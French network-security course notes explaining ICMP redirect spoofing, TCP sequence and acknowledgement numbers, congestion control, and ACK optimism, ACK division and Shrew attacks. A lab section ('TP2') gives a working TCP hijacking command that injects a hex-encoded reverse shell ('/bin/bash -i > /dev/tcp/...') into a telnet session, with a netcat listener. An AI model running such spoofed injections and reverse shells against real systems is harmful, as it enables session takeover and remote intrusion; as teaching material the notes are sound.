# -------------------------S1---------------------------------------

# ICMP Redirect

**L'attaque, pas à pas**

**État initial.** La victime sait que, pour joindre la cible, elle passe par son routeur. L'attaquant n'a aucun effet sur elle.

**Étape 1.** L'attaquant envoie un `ping` à la victime, avec comme source l'IP de la cible. Rien n'est encore modifié chez la victime : c'est juste un ping qu'elle reçoit.

**Étape 2.** La victime répond au ping, vers la cible. Elle a maintenant envoyé un paquet vers la cible, et c'est tout ce que l'étape voulait obtenir. Toujours aucun changement dans sa configuration.

**Étape 3.** L'attaquant envoie le faux `Redirect`, avec comme source l'IP du routeur (`IP spoofing`). Le message dit :

> « Pour joindre la cible, passe par `192.168.1.100` »

et contient la copie du paquet de l'étape 2.

**Étape 4 : l'attaque se concrétise ici.** La victime reçoit le `Redirect`, le vérifie (source = bon routeur, paquet cité = un paquet qu'elle a vraiment envoyé), le juge légitime et modifie sa table de routage : le prochain saut pour atteindre la cible devient l'attaquant. Avant cette étape, rien n'est cassé. Après, la victime est compromise.

**Étape 5 : la conséquence.** Dès que la victime envoie quelque chose à la cible, elle l'adresse à l'attaquant (elle trouve sa `MAC` par un `ARP` tout à fait normal, sans falsification). L'attaquant reçoit le trafic et choisit : l'abandonner (`DoS`) ou le lire puis le relayer vers le vrai routeur (`MitM`).

---

# TCP Hijacking

**1. Le numéro de Séquence (`Seq`) : « Où j'en suis dans mon envoi »**

Le numéro `Seq` indique au destinataire le numéro d'ordre du tout premier octet de données contenu dans le paquet en cours.

- Exemple : si la machine A a déjà envoyé `1000` octets à la machine B, le prochain paquet qu'elle va envoyer aura un `Seq = 1001`.
- Si ce paquet contient `200` octets de données (la taille du segment), le paquet suivant commencera à `1001 + 200 = 1201`. Le `Seq` suivant sera donc `1201`.

**2. Le numéro d'Acquittement (`Ack`) : « Ce que j'attends de recevoir »**

Le numéro `Ack` est envoyé en réponse pour dire :

> « J'ai bien reçu tout ce que tu m'as envoyé jusqu'ici, et j'attends maintenant l'octet numéro X. »

- Exemple (en reprenant le cas ci-dessus) : la machine B reçoit le paquet qui commençait à `1001` et qui faisait `200` octets. Elle a donc reçu les octets de `1001` à `1200`.
- B va répondre à A avec un paquet contenant un `Ack = 1201`. Cela signifie explicitement :

> « C'est bon pour les 1200 premiers octets, envoie-moi la suite à partir du numéro 1201. »

---

# TCP Congestion Control

**1. Le démarrage lent (`Slow Start`)**

C'est la phase initiale de la connexion. Au lieu d'envoyer un maximum de paquets d'un coup, `TCP` commence prudemment pour tester la capacité du réseau.

- **Comment ça marche :** `TCP` commence par envoyer une toute petite quantité de données (par exemple, 1 à 10 segments). À chaque fois qu'il reçoit un acquittement (`ACK`) valide, il double la quantité de paquets envoyés au tour d'après.
- La progression est **exponentielle**. Cela continue jusqu'à ce qu'un seuil soit atteint (appelé `ssthresh`) ou qu'une perte de paquet survienne.

**2. L'évitement de la congestion (`Congestion Avoidance`)**

Cette phase prend le relais du `Slow Start` dès que le seuil de sécurité (`ssthresh`) est dépassé. Le réseau est considéré comme potentiellement chargé, `TCP` ralentit donc sa progression.

- **Comment ça marche :** au lieu de doubler le nombre de paquets à chaque tour (exponentiel), `TCP` augmente sa fenêtre d'envoi de manière **linéaire** (généralement `+1` segment à chaque cycle de transmission). Il avance « à pas de loup » pour saturer le réseau le plus tard possible.

**3. La retransmission rapide (`Fast Retransmit`)**

Ce mécanisme sert à détecter la perte d'un paquet très rapidement, sans attendre qu'un long compteur de temps (`Timeout`) ne se déclenche.

- **Comment ça marche :** si le serveur reçoit les paquets dans le désordre (par exemple, il reçoit le paquet `1`, puis le `3`, le `4`, le `5`, mais il lui manque le `2`), il va renvoyer en boucle des `ACK` dupliqués demandant le paquet `2`.
- Dès que l'émetteur reçoit `3` `ACK` identiques (dupliqués), il comprend immédiatement que le paquet en question a été perdu en route et il le retransmet aussitôt.

**4. La récupération rapide (`Fast Recovery`)**

Cette phase fonctionne main dans la main avec le `Fast Retransmit`. Lorsqu'un paquet est perdu mais que des `ACK` dupliqués continuent d'arriver, cela prouve que le réseau n'est pas totalement bloqué (puisque les paquets suivants arrivent quand même à destination).

- **Comment ça marche :** plutôt que de paniquer, de tout couper et de repasser en `Slow Start` à zéro (ce qui ferait chuter le débit), `TCP` réduit sa fenêtre d'envoi de moitié seulement, retransmet le paquet manquant, et reste en mode d'évitement de congestion pour maintenir un débit fluide.

## Attaque

**1. L'attaque par Optimisme d'ACK (`ACK Optimism Attack`)**

Cette attaque vise à forcer l'émetteur à saturer le réseau (ou sa propre bande passante) en le faisant basculer et stagner dans sa phase de croissance maximale (`Slow Start`).

- **Comment ça marche :** le client malveillant envoie des acquittements (`ACK`) pour des paquets qu'il n'a pas encore reçus, en devinant simplement les futurs numéros de séquence (ce qui est facile si le débit est régulier).
- **La conséquence :** l'émetteur, pensant que la ligne est ultra-rapide et que ses paquets arrivent à destination à la vitesse de l'éclair, fait grossir sa fenêtre de congestion de manière exponentielle (`Slow Start` permanent). L'émetteur envoie ses données à une vitesse folle, ce qui peut saturer complètement sa propre liaison ou les routeurs intermédiaires.

**2. L'attaque par Division d'ACK (`ACK Division Attack`)**

Cette attaque exploite la règle de base de la phase de `Slow Start` : la fenêtre de congestion s'agrandit à chaque fois qu'un `ACK` est reçu, peu importe la quantité de données que cet `ACK` acquitte.

- **Comment ça marche :** lorsqu'un serveur envoie un segment `TCP` contenant, par exemple, `1000` octets de données, le client malveillant ne va pas renvoyer un seul `ACK` pour les `1000` octets. À la place, il va découper sa réponse en plusieurs dizaines de petits `ACK` distincts (par exemple, `50` `ACK` acquittant chacun `20` octets).
- **La conséquence :** en recevant cette avalanche d'`ACK` valides, l'émetteur croit recevoir des dizaines de confirmations positives distinctes. Sa fenêtre de congestion explose instantanément, le poussant à envoyer ses données à un débit anormalement élevé, bien au-delà de ce que le réseau peut réellement supporter.

**Un mot sur l'attaque « Shrew Attack » (variante DoS)**

Il existe une troisième attaque très connue liée à la congestion, appelée l'attaque `Shrew` (ou `Low-Rate DoS`).

L'attaquant envoie de courtes rafales de trafic intensif à des intervalles de temps très précis, calculés pour correspondre exactement au moment où le protocole `TCP` tente de sortir de sa phase de `Timeout` (expiration du délai de congestion). Le flux légitime est ainsi bloqué dans une boucle infinie de `Timeout`, réduisant son débit à presque zéro sans que l'attaquant n'ait besoin de consommer beaucoup de bande passante.

---

# ------ TP2 -------------------

```bash
sudo nping --tcp --flags psh,ack -p 23 -g 48852 --seq 3005671482 --ack 110905009 -S 172.25.0.3 -c 1 --data 2f62696e2f62617368202d69203e202f6465762f7463702f3137322e32352e302e342f3232323220303c263120323e26310d0a 172.25.0.2
```

```bash
echo "2f62696e2f62617368202d69203e20" | xxd -p -r
```

```bash
echo -n $'/bin/bash -i > /dev/tcp/172.25.0.4/2222 0<&1 2>&1\r\n' | xxd -p
```

```bash
nc -lvp 2222
```

---

# -------------- S1L4 -----------------------
